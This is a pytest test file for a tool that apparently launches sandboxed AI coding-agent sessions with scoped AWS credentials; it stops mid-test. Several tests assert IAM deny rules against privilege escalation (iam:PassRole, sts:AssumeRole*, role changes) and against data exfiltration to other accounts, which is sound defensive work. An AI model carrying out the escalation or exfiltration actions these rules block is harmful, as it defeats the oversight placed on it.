"""Session lifecycle, metadata and the shared-auth migration."""

import builtins
import json
import subprocess as subprocess_module
import os
import signal
import time
from datetime import datetime, timezone
from pathlib import Path, PurePosixPath
from types import SimpleNamespace

import boto3
import pytest
from botocore.exceptions import ClientError
from botocore.stub import ANY, Stubber

from cactus import session as session_module
from cactus.config import (
    DEFAULT_SESSION_POLICY_ARN,
    Config,
    EgressConfig,
    Layout,
    OwnRole,
    PoliciesConfig,
    PolicyCheckConfig,
    PolicyRule,
    PolicySpec,
)
from cactus.agents import CLAUDE_CODE
from cactus.credentials import AWS_MOUNT
from cactus.devcontainer import (
    CONTEXT_FILE,
    PERM_COMMAND,
    WorkspaceSafetyError,
    check_workspace_location,
    network_name,
    workspace_hash,
)
from cactus.gitguard import snapshot_git_state
from cactus.login import CREDENTIALS_FILE
from cactus.notify import read_notifications
from cactus.permissions import EditorError, read_log
from cactus.escalation import ROLE_PROTECTION_CHECKED
from cactus.policies import ASSUME_ROLE_DENY_SID
from cactus.session import (
    Session,
    SessionError,
    SessionMetadata,
    format_policy_table,
    generate_session_id,
    list_sessions,
    load_metadata,
    save_metadata,
    start_options,
    stop_workspace,
    source_identity_for,
    username_from_arn,
)

from .conftest import assume_role_response, stubbed_sts

RO = DEFAULT_SESSION_POLICY_ARN
ROLE_SELF_DENIES = {"sts:AssumeRole", *ROLE_PROTECTION_CHECKED}


def use_sts(monkeypatch, sts, region="us-east-1"):
    """Every host profile gets the same (stubbed) STS client; IAM is never reached."""
    use_aws(monkeypatch, lambda profile: {"sts": sts}, region)


def use_aws(monkeypatch, clients_for, region="us-east-1"):
    """`clients_for(profile)` -> {"sts": client, "iam": client}, and optionally the profile's "credentials"."""
    def fake_session(profile_name=None, region_name=None):
        clients = clients_for(profile_name)
        return SimpleNamespace(client=lambda svc, **_: clients[svc], region_name=region_name or region,
                               get_credentials=lambda: clients.get("credentials"))

    monkeypatch.setattr(session_module.boto3, "Session", fake_session)


def make_session(config, workspace, layout, **kwargs):
    kwargs.setdefault("launch_ide", False)
    kwargs.setdefault("assume_yes", True)
    return Session(config, str(workspace), layout=layout, **kwargs)


class TestHelpers:
    def test_session_id_format_and_uniqueness(self):
        ids = {generate_session_id() for _ in range(50)}
        assert len(ids) == 50
        assert all(i.startswith("cactus-") and len(i) == 23 for i in ids)

    @pytest.mark.parametrize(
        "arn,expected",
        [
            ("arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe@example.com", "jane.doe@example.com"),
            ("arn:aws:iam::123456789012:user/john.doe", "john.doe"),
            ("arn:aws:iam::123456789012:root", "root"),
            # Returned verbatim: it has to stay comparable with aws:userid.
            ("arn:aws:sts::1:assumed-role/R/bad name!", "bad name!"),
            ("arn:aws:sts::1:assumed-role/R/" + "x" * 80, "x" * 80),
        ],
    )
    def test_username_from_arn(self, arn, expected):
        assert username_from_arn(arn) == expected

    @pytest.mark.parametrize(
        "arn,expected",
        [
            ("arn:aws:sts::1:assumed-role/AWSReservedSSO_Admin_abc/jane.doe@example.com", "jane.doe@example.com"),
            ("arn:aws:iam::1:user/john.doe", "john.doe"),
            # Anything STS would not take unchanged is not declared at all: a
            # rewritten value is not the caller's name, and a trust policy that
            # binds sts:SourceIdentity to aws:userid would refuse it anyway.
            ("arn:aws:sts::1:assumed-role/R/bad name!", None),
            ("arn:aws:sts::1:assumed-role/R/" + "x" * 80, None),
            ("arn:aws:sts::1:assumed-role/R/a", None),  # STS wants at least 2 characters
        ],
    )
    def test_source_identity_for(self, arn, expected):
        assert source_identity_for(arn) == expected


class TestMetadata:
    def test_roundtrip_through_file(self, tmp_path):
        original = SessionMetadata(
            session_id="claude-1",
            start_time="2024-01-01T00:00:00+00:00",
            profiles=["default"],
            accounts=["123456789012"],
            regions={"default": "eu-west-1"},
            session_policies={"default": {"managed": [RO], "inline": {}, "inline_file": None}},
            access_key_ids=["ASIA1", "ASIA2"],
            access_keys={"default": ["ASIA1", "ASIA2"]},
            workspace_path="/home/user/project",
        )
        save_metadata(original, tmp_path / "s")
        loaded = load_metadata(tmp_path / "s")
        assert loaded == original
        assert os.stat(tmp_path / "s" / "meta.json").st_mode & 0o777 == 0o600

    def test_unknown_keys_are_ignored_on_load(self):
        """Includes keys from earlier versions, such as task_description."""
        meta = SessionMetadata.from_dict({"session_id": "x", "start_time": "t", "git_dirs_at_start": [], "task_description": "old"})
        assert meta.session_id == "x"
        assert meta.end_time is None

    def test_main_group_metadata_still_loads(self):
        """meta.json written before Improve had session_policies as profile -> [arns]."""
        meta = SessionMetadata.from_dict({"session_id": "x", "start_time": "t", "session_policies": {"default": [RO]}})
        assert meta.session_policies == {"default": [RO]}
        assert meta.access_keys == {}

    def test_load_missing(self, tmp_path):
        assert load_metadata(tmp_path) is None

    def test_list_sessions_newest_first(self, layout):
        for i, sid in enumerate(["claude-a", "claude-b", "claude-c"]):
            save_metadata(SessionMetadata(sid, f"2024-01-0{i + 1}T00:00:00+00:00"), layout.session_dir(sid))
        (layout.sessions / "junk").mkdir()
        assert [m.session_id for m in list_sessions(layout, limit=2)] == ["claude-c", "claude-b"]
        assert list_sessions(layout.__class__(layout.base / "nope")) == []


class TestLifecycle:
    """start() delivers credentials, stop() removes every trace."""

    def test_start_and_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts, region="eu-west-1")
        ws_hash = workspace_hash(str(workspace))
        session = make_session(Config(), workspace, layout)

        session.start()

        aws_dir = layout.aws_dir(session.session_id)
        assert aws_dir == session.aws_dir
        creds = json.loads((aws_dir / "default.json").read_text())
        assert creds["AccessKeyId"] == "ASIAEXAMPLE000000"
        # `[default]` is opt-in (`default_profile`); the profile keeps its own name.
        config_text = (aws_dir / "config").read_text()
        assert "[profile default]" in config_text and "[default]\n" not in config_text
        assert json.loads(layout.active_file(ws_hash).read_text()) == {"session_id": session.session_id, "pid": os.getpid(), "api": False,
                                                                     "workspace": session.workspace_path}
        assert network_name(ws_hash) in quiet_host.networks
        devcontainer = json.loads(session._devcontainer_file().read_text())
        assert any(f"/sessions/{session.session_id}/aws," in m for m in devcontainer["mounts"])

        meta = load_metadata(session.session_dir)
        assert meta.profiles == ["default"]
        assert meta.accounts == ["123456789012"]
        assert meta.regions == {"default": "eu-west-1"}
        assert meta.access_key_ids == ["ASIAEXAMPLE000000"]
        assert meta.access_keys == {"default": ["ASIAEXAMPLE000000"]}
        assert meta.session_policies["default"]["managed"] == [RO]
        assert meta.session_policies["default"]["inline"]["Statement"][0]["Sid"] == ASSUME_ROLE_DENY_SID
        assert meta.session_policies["default"]["inline_file"] is None
        assert meta.end_time is None
        params = session._states[0].params
        # The RoleSessionName identifies the session and nothing else: it keeps
        # the claude- prefix the trust policy requires, and carries no user name
        # (anyone able to assume the role could have put one there). The user
        # travels as the source identity instead.
        assert params.session_name == f"session-{session.session_id.removeprefix('cactus-')}"
        assert "jane.doe" not in params.session_name
        assert params.source_identity == "jane.doe"
        assert meta.source_identities == {"default": "jane.doe"}
        assert meta.caller_arns == {"default": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe"}
        assert params.policy_arns == [RO]
        assert ASSUME_ROLE_DENY_SID in params.inline_policy
        assert "ReadOnlyAccess" in capsys.readouterr().out  # the policy table

        quiet_host.container_for(str(workspace), "c0ffee000000")
        session.stop()
        session.stop()  # idempotent

        assert not aws_dir.exists()
        assert not layout.active_file(ws_hash).exists()
        assert quiet_host.containers == {}
        assert network_name(ws_hash) not in quiet_host.networks
        assert load_metadata(session.session_dir).end_time is not None
        # analysis.auto_minutes is OFF by default: nothing is sent to a model unless
        # the user asked for it, and the line at the end is the command, nothing else.
        out = capsys.readouterr().out
        assert f"Activity report: cactus scan {session.session_id} (in ~5 min)" in out
        assert quiet_host.auto_report_cmds == []
        stubber.assert_no_pending_responses()

    def test_stop_schedules_the_report_when_analysis_auto_is_on(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """analysis.auto_minutes: N brings back the detached report run after the session ends (O1)."""
        from cactus.config import AnalysisConfig

        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(analysis=AnalysisConfig(auto_minutes=5)), workspace, layout)
        session.start()
        capsys.readouterr()
        session.stop()

        assert "Automatic analysis scheduled" in capsys.readouterr().out
        assert quiet_host.auto_report_cmds and session.session_id in quiet_host.auto_report_cmds[0]

    def test_escalation_guard_inline_adds_the_level_denies(self, monkeypatch, quiet_host, layout, workspace):
        """escalation_guard.inline + level medium: the inline policy carries the level's deny set (O2)."""
        from cactus.config import EscalationConfig

        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        config = Config(escalation_guard=EscalationConfig(level="medium", inline=True))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["CactusDenyMedium"]
            assert "iam:PassRole" in inline[0]["Action"] and "sts:AssumeRole*" in inline[0]["Action"]
            meta = load_metadata(session.session_dir)
            assert meta.session_policies["default"]["inline"]["Statement"][-1]["Sid"] == "CactusDenyMedium"
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_exfiltration_guard_adds_its_denies_for_the_profiles_account(self, monkeypatch, quiet_host, layout,
                                                                          workspace):
        """egress.exfiltration_guard: the three statements, written for the account the profile is in."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(egress=EgressConfig(exfiltration_guard="org")), workspace, layout,
                               options=start_options(str(workspace), exfiltration_guard="org"))
        session.start()
        try:
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["CactusDenyAssumeRole", "CactusDenyExfilWrite",
                                                 "CactusDenyExfilShare", "CactusDenyExfilFn"]
            assert inline[1]["Condition"] == {"StringNotEquals": {"aws:ResourceAccount": "123456789012",
                                                                  "aws:ResourceOrgID": "${aws:PrincipalOrgID}"}}
            meta = load_metadata(session.session_dir)
            assert meta.start_options["exfiltration_guard"] == "org"
            assert meta.session_policies["default"]["inline"]["Statement"][-1]["Sid"] == "CactusDenyExfilFn"
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_the_raised_medium_guard_keeps_the_exfiltration_denies(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions", lambda iam, policy, role_arn: ["iam:PassRole"])
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        session = make_session(Config(egress=EgressConfig(exfiltration_guard="account")), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert sids == ["CactusDenyMedium", "CactusDenyExfilWrite", "CactusDenyExfilShare", "CactusDenyExfilFn"]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_leaves_aws_to_the_aws_mcp_server(self, monkeypatch, quiet_host, layout, workspace):
        """mcp_only: the deny in the session policy, the server given to the agent, the agent told so."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(mcp_only=True), workspace, layout)
        session.start()
        try:
            state = session._states[0]
            inline = json.loads(state.params.inline_policy)["Statement"]
            assert inline[-1] == {"Sid": "CactusDenyOutsideMcp", "Effect": "Deny", "Action": "*", "Resource": "*",
                                  "Condition": {"BoolIfExists": {"aws:ViaAWSMCPService": "false",
                                                                 "aws:IsMcpServiceAction": "false",
                                                                 "aws:ViaAWSService": "false"}}}
            context = layout.context_dir(session.session_id)
            server = json.loads((context / "managed-mcp.json").read_text())["mcpServers"]["aws-mcp"]
            assert server["command"] == "mcp-proxy-for-aws-cli"
            assert server["args"][-2:] == ["--profile", state.name]
            assert f"AWS_REGION={state.region}" in server["args"]
            instructions = (context / CONTEXT_FILE).read_text()
            assert "AWS works only through the `aws-mcp` MCP server" in instructions
            assert "pick the credentials up from `~/.aws/config`" not in instructions
            assert "AWS through MCP only" in "\n".join(format_policy_table(session._states))
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_off_says_and_adds_nothing(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert "CactusDenyOutsideMcp" not in sids
            context = layout.context_dir(session.session_id)
            assert not (context / "managed-mcp.json").exists()
            assert "aws-mcp" not in (context / CONTEXT_FILE).read_text()
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_without_requests_still_tells_the_agent(self, monkeypatch, quiet_host, layout, workspace):
        """No permission requests, so no AWS rules: the way to AWS is said all the same."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(ask_access=False, mcp_only=True), workspace, layout)
        session.start()
        try:
            text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert "## AWS access" in text and "the `aws-mcp` MCP server" in text
            assert "aws_profile" not in text  # one profile: nothing to pick
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_the_raised_medium_guard_keeps_the_mcp_only_deny(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions", lambda iam, policy, role_arn: ["iam:PassRole"])
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        session = make_session(Config(mcp_only=True), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert sids == ["CactusDenyMedium", "CactusDenyOutsideMcp"]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_a_remote_instance_in_the_same_account_is_denied(self, monkeypatch, quiet_host, layout, workspace):
        """remotehost.py: the profiles of the instance's account get the deny on it; other accounts do not."""
        from cactus.remote import instance_deny_statements

        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.extra_deny = {"123456789012": instance_deny_statements()}
        session.start()
        try:
            sids = [s["Sid"] for s in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert {"CactusRemoteHost", "CactusRemoteTag", "CactusRemote"} <= set(sids)
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()
        other = make_session(Config(), workspace, layout)
        other.extra_deny = {"999999999999": instance_deny_statements()}
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        other.start()
        try:
            assert "CactusRemoteHost" not in other._states[0].params.inline_policy
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            other.stop()

    def test_a_local_session_in_the_remote_account_is_denied_it_too(self, monkeypatch, quiet_host, layout, workspace):
        """COMP-1, RHOST-1: the accounts this computer runs remote sessions in, known with no AWS call."""
        from cactus.remote import RemoteState

        RemoteState(id="r20260101-100000-aaaaaa", workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1",
                    status="fetched", instance_account="123456789012").save(layout)
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert {"CactusRemoteHost", "CactusRemote"} <= set(sids)
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_broad_iam_privileges_raise_the_guard_to_medium(self, monkeypatch, quiet_host, layout, workspace):
        """Admin session on an admin role: medium is applied without a terminal (UI, --yes) and recorded."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions",
                            lambda iam, policy, role_arn: ["iam:PassRole", "iam:CreateRole"])
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["CactusDenyMedium"]
            assert load_metadata(session.session_dir).guard_raised == {"default": ["iam:PassRole", "iam:CreateRole"]}
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000003")
            session.stop()

    def test_extra_extensions_are_named_with_what_they_can_reach(self, monkeypatch, quiet_host, layout, workspace,
                                                                 capsys):
        """An extension in the container can ask the host's VS Code for its GitHub account: said at the start."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(extensions=["github.vscode-pull-request-github"]), workspace, layout)
        session.start()
        try:
            out = capsys.readouterr().out
            assert "github.vscode-pull-request-github" in out and "GitHub account you are signed in with" in out
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000010")
            session.stop()

    def test_a_level_chosen_for_the_session_is_left_alone(self, monkeypatch, quiet_host, layout, workspace):
        """`-g off`, or the UI's slider: the user was shown the guard before the start and answered."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions",
                            lambda iam, policy, role_arn: ["iam:PassRole"])
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        session = make_session(Config(), workspace, layout,
                               options=start_options(str(workspace), escalation_guard="off"))
        session.start()
        try:
            assert "iam:PassRole" not in session._states[0].params.inline_policy
            assert load_metadata(session.session_dir).guard_raised == {}
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000009")
            session.stop()

    def test_the_terminal_can_decline_the_medium_guard(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions", lambda iam, policy, role_arn: ["iam:PassRole"])
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        replies = iter(["n", "y"])  # decline the guard, confirm the policy table
        monkeypatch.setattr("builtins.input", lambda prompt: next(replies))
        session = make_session(Config(), workspace, layout, assume_yes=False)
        session.start()
        try:
            assert "iam:PassRole" not in session._states[0].params.inline_policy
            assert load_metadata(session.session_dir).guard_raised == {}
            # Declined or not, the role itself cannot be changed by the session.
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["CactusDenyAssumeRole", "CactusDenyRoleChange"]
            assert inline[1]["Resource"] == ["arn:aws:iam::123456789012:role/CactusAgentRole",
                                             "arn:aws:iam::123456789012:policy/CactusAgentRole-*"]
            assert "iam:*RolePolicy" in inline[1]["Action"]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000004")
            session.stop()

    @pytest.mark.parametrize("self_denies, broad, no_role, sids", [
        # The role template: it denies AssumeRole and changes to itself; nothing to add.
        (ROLE_SELF_DENIES, [], False, []),
        (ROLE_SELF_DENIES, ["iam:PassRole"], False, []),
        # An older role template: no deny on new versions of its policies.
        (ROLE_SELF_DENIES - {"iam:CreatePolicyVersion"}, [], False, ["CactusDenyAssumeRole"]),
        (ROLE_SELF_DENIES - {"iam:CreatePolicyVersion"}, ["iam:PassRole"], False,
         ["CactusDenyAssumeRole", "CactusDenyRoleChange"]),
        # A role that denies AssumeRole but can be changed: the session keeps its own deny.
        ({"sts:AssumeRole"}, [], False, ["CactusDenyAssumeRole"]),
        ({"sts:AssumeRole"}, ["iam:PassRole"], False, ["CactusDenyAssumeRole", "CactusDenyRoleChange"]),
        # A profile's own role (no_role) always keeps it.
        (ROLE_SELF_DENIES, [], True, ["CactusDenyAssumeRole"]),
        # Nothing could be read: the deny stays.
        (None, [], False, ["CactusDenyAssumeRole"]),
    ])
    def test_the_assume_role_deny_follows_the_role(self, monkeypatch, quiet_host, layout, workspace, capsys,
                                                    self_denies, broad, no_role, sids):
        """`-g off` chosen: the session's denies are only what its role does not already deny."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions", lambda iam, policy, role_arn: broad)
        def denies(iam, role_arn):
            if self_denies is None:
                raise RuntimeError("AccessDenied: iam:SimulatePrincipalPolicy")
            return set(self_denies)
        monkeypatch.setattr(session_module, "role_self_denies", denies)
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        if no_role:  # a profile with a role_arn
            monkeypatch.setattr(session_module, "profile_role", lambda p, rule: session_module.ProfileRole(
                "arn:aws:iam::123456789012:role/OrganizationAccountAccessRole", "src"))
            monkeypatch.setattr(Session, "_own_credentials", lambda self, profiles: None)
        config = Config(no_role=[OwnRole("*")] if no_role else [])
        session = make_session(config, workspace, layout, options=start_options(str(workspace), escalation_guard="off"))
        session.start()
        try:
            inline = session._states[0].params.inline_policy
            assert [st["Sid"] for st in json.loads(inline)["Statement"]] == sids if sids else inline is None
            if not sids:
                assert "(none: the role denies sts:AssumeRole*)" in capsys.readouterr().out
                assert load_metadata(session.session_dir).session_policies["default"]["inline"] is None
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000011")
            session.stop()

    @pytest.mark.parametrize("self_denies, statement, protected", [
        (set(), {"Effect": "Allow", "Action": "iam:PutRolePolicy", "Resource": "*"}, True),
        (set(), {"Effect": "Allow", "Action": "iam:*", "Resource": "*"}, True),
        (set(), {"Effect": "Allow", "Action": "s3:PutObject", "Resource": "*"}, False),
        (ROLE_SELF_DENIES, {"Effect": "Allow", "Action": "iam:PutRolePolicy", "Resource": "*"}, False),
    ])
    def test_a_grant_that_can_change_the_role_gets_its_protection(self, monkeypatch, quiet_host, layout, workspace,
                                                                  self_denies, statement, protected):
        """The start decided on what the role allowed then; a grant of IAM changes comes later."""
        sts, _ = stubbed_sts(assume_role_responses=2)
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "effective_escalation_actions", lambda iam, policy, role_arn: [])
        monkeypatch.setattr(session_module, "role_self_denies", lambda iam, role_arn: set(self_denies))
        monkeypatch.setattr(Session, "_iam_client", lambda self, state: object())
        session = make_session(perm_config(), workspace, layout,
                               options=start_options(str(workspace), escalation_guard="off"))
        session.start()
        try:
            drop_request(session, "100", {**REQUEST, "statements": [statement]})
            session.handle_requests(prompt_input=lambda _: "y")
            assert read_response(session, "100")["status"] == "approved"
            sids = [st.get("Sid") for st in json.loads(session._states[0].params.inline_policy)["Statement"]]
            assert ("CactusDenyRoleChange" in sids) is protected
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000012")
            session.stop()

    def test_default_inline_is_the_assume_role_deny_only(self, monkeypatch, quiet_host, layout, workspace):
        """With the guard not applied inline (default), nothing new is denied inline: deploys are not blocked."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["CactusDenyAssumeRole"]
            assert "iam:PassRole" not in session._states[0].params.inline_policy
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000002")
            session.stop()

    def test_multi_profile_with_rules(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        """Two profiles, two accounts, two policies, one container config."""
        inline = tmp_path / "extra.json"
        inline.write_text(json.dumps({"Version": "2012-10-17", "Statement": [
            {"Sid": "Extra", "Effect": "Allow", "Action": "lambda:ListFunctions", "Resource": "*"}]}))
        stubs = {
            "dev-a": stubbed_sts(account="111111111111"),
            "prod-x": stubbed_sts(account="222222222222"),
        }
        use_aws(monkeypatch, lambda p: {"sts": stubs[p][0]})
        config = Config(
            profiles=["dev-*", "prod-x"],
            policies=PoliciesConfig(rules=[
                PolicyRule(match=["dev-*"], spec=PolicySpec(managed=[RO, "arn:aws:iam::aws:policy/AWSLambda_FullAccess"], inline_file=inline)),
            ]),
        )
        monkeypatch.setattr(Session, "_available_profiles", staticmethod(lambda: ["dev-a", "prod-x"]))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            assert [s.name for s in session._states] == ["dev-a", "prod-x"]
            config_text = (session.aws_dir / "config").read_text()
            assert f"[profile dev-a]\ncredential_process = cat {AWS_MOUNT}/dev-a.json" in config_text
            assert f"[profile prod-x]\ncredential_process = cat {AWS_MOUNT}/prod-x.json" in config_text
            assert (session.aws_dir / "dev-a.json").exists() and (session.aws_dir / "prod-x.json").exists()

            meta = load_metadata(session.session_dir)
            assert meta.profiles == ["dev-a", "prod-x"]
            assert meta.accounts == ["111111111111", "222222222222"]
            assert meta.session_policies["dev-a"]["managed"] == [RO, "arn:aws:iam::aws:policy/AWSLambda_FullAccess"]
            assert meta.session_policies["dev-a"]["inline_file"] == str(inline)
            assert [s["Sid"] for s in meta.session_policies["dev-a"]["inline"]["Statement"]] == ["Extra", ASSUME_ROLE_DENY_SID]
            assert meta.session_policies["prod-x"]["managed"] == [RO]  # default
            assert session._states[1].params.role_arn == "arn:aws:iam::222222222222:role/CactusAgentRole"
            assert sorted(meta.access_keys) == ["dev-a", "prod-x"]
        finally:
            session.stop()

    def test_role_per_profile(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """`roles` picks the IAM role by profile; the table and meta.json show which one."""
        stubs = {"dev-a": stubbed_sts(account="1" * 12), "prod-x": stubbed_sts(account="2" * 12)}
        use_aws(monkeypatch, lambda p: {"sts": stubs[p][0]})
        config = Config(profiles=["dev-a", "prod-x"], role_name="ClaudeDev", roles={"prod-*": "ClaudeReadOnly"})
        session = make_session(config, workspace, layout)
        session.start()
        try:
            assert session._states[0].params.role_arn == "arn:aws:iam::111111111111:role/ClaudeDev"
            assert session._states[1].params.role_arn == "arn:aws:iam::222222222222:role/ClaudeReadOnly"
            meta = load_metadata(session.session_dir)
            assert meta.roles == {
                "dev-a": "arn:aws:iam::111111111111:role/ClaudeDev",
                "prod-x": "arn:aws:iam::222222222222:role/ClaudeReadOnly",
            }
            out = capsys.readouterr().out
            assert "ClaudeDev" in out and "ClaudeReadOnly" in out
        finally:
            session.stop()

    def test_profile_own_role(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """no_role: the profile's role_arn, assumed from its source profile, with the AssumeRole deny even guard off."""
        role_arn = "arn:aws:iam::333333333333:role/OrganizationAccountAccessRole"
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "UserId": "u",
                                                     "Arn": "arn:aws:sts::111111111111:assumed-role/AWSReservedSSO_Admin_abc/jane"})
        stubber.add_response("assume_role", assume_role_response(), {
            "RoleArn": role_arn, "RoleSessionName": ANY,
            "DurationSeconds": 3600, "PolicyArns": [{"arn": RO}], "Policy": ANY,
            "SourceIdentity": "jane", "ExternalId": "ext-1"})
        stubber.activate()
        asked = []
        use_aws(monkeypatch, lambda p: asked.append(p) or {"sts": sts})
        monkeypatch.setattr(session_module, "profile_role",
                            lambda p, rule: session_module.ProfileRole(role_arn, "mgmt-sso", "ext-1"))
        from cactus.config import EscalationConfig
        config = Config(profiles=["mgmt-admin"], no_role=[OwnRole("mgmt-*")],
                        escalation_guard=EscalationConfig.for_session("off"))
        session = make_session(config, workspace, layout)
        monkeypatch.setattr(session, "_guard_broad_profiles", lambda: None)
        session.start()
        try:
            state = session._states[0]
            assert state.params.role_arn == role_arn and state.account_id == "333333333333"
            assert "mgmt-sso" in asked  # the AssumeRole is made from the source profile
            inline = json.loads(state.params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == [ASSUME_ROLE_DENY_SID]
            assert inline[0]["Action"] == ["sts:AssumeRole*"] and inline[0]["Effect"] == "Deny"
            assert load_metadata(session.session_dir).roles == {"mgmt-admin": role_arn}
            assert "no cactus role" in capsys.readouterr().out
            assert state.host_role is None  # the profile's own credentials are that role
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    @pytest.mark.parametrize("root_has_role", [True, False])
    def test_profile_role_from_a_named_source(self, monkeypatch, quiet_host, layout, workspace, capsys, root_has_role):
        """-p 'acme-*:OrgRole/n@acme-mgmt': the role of each profile's account, assumed from the source; the
        source, matched by the glob too, is a session profile on its own account's role when it has one, and
        left out when not; the host's IAM calls go through that role."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        profiles = 2 if root_has_role else 1
        for _ in range(profiles):  # every profile's identity first, then the AssumeRoles
            stubber.add_response("get_caller_identity", {"Account": "111111111111", "UserId": "u",
                                                         "Arn": "arn:aws:sts::111111111111:assumed-role/AWSReservedSSO_Admin_abc/jane"})
        for i in range(profiles):
            stubber.add_response("assume_role", assume_role_response(f"ASIAEXAMPLE{i:06d}"))
        stubber.activate()
        asked, looked_up = [], []

        def get_role(RoleName):
            looked_up.append(RoleName)
            if not root_has_role:
                raise ClientError({"Error": {"Code": "NoSuchEntity", "Message": "no"}}, "GetRole")
            return {"Role": {}}
        use_aws(monkeypatch, lambda p: asked.append(p) or {"sts": sts, "iam": SimpleNamespace(get_role=get_role)})
        accounts = {"acme-dev": "222222222222", "acme-mgmt": "111111111111"}
        monkeypatch.setattr(session_module, "profile_role", lambda p, rule: session_module.ProfileRole(
            f"arn:aws:iam::{accounts[p]}:role/OrgRole", rule.source, switched=False))
        hosts = []
        monkeypatch.setattr(session_module, "role_session",
                            lambda role, session_id, region: hosts.append(role) or SimpleNamespace(client=lambda svc: svc))
        monkeypatch.setattr(Session, "_available_profiles", staticmethod(lambda: ["acme-dev", "acme-mgmt"]))
        config = Config(profiles=["acme-*"], no_role=[OwnRole("acme-*", "OrgRole", "acme-mgmt")])
        session = make_session(config, workspace, layout)
        monkeypatch.setattr(session, "_guard_broad_profiles", lambda: None)
        monkeypatch.setattr(session, "_prune_revocations", lambda state: None)
        session.start()
        try:
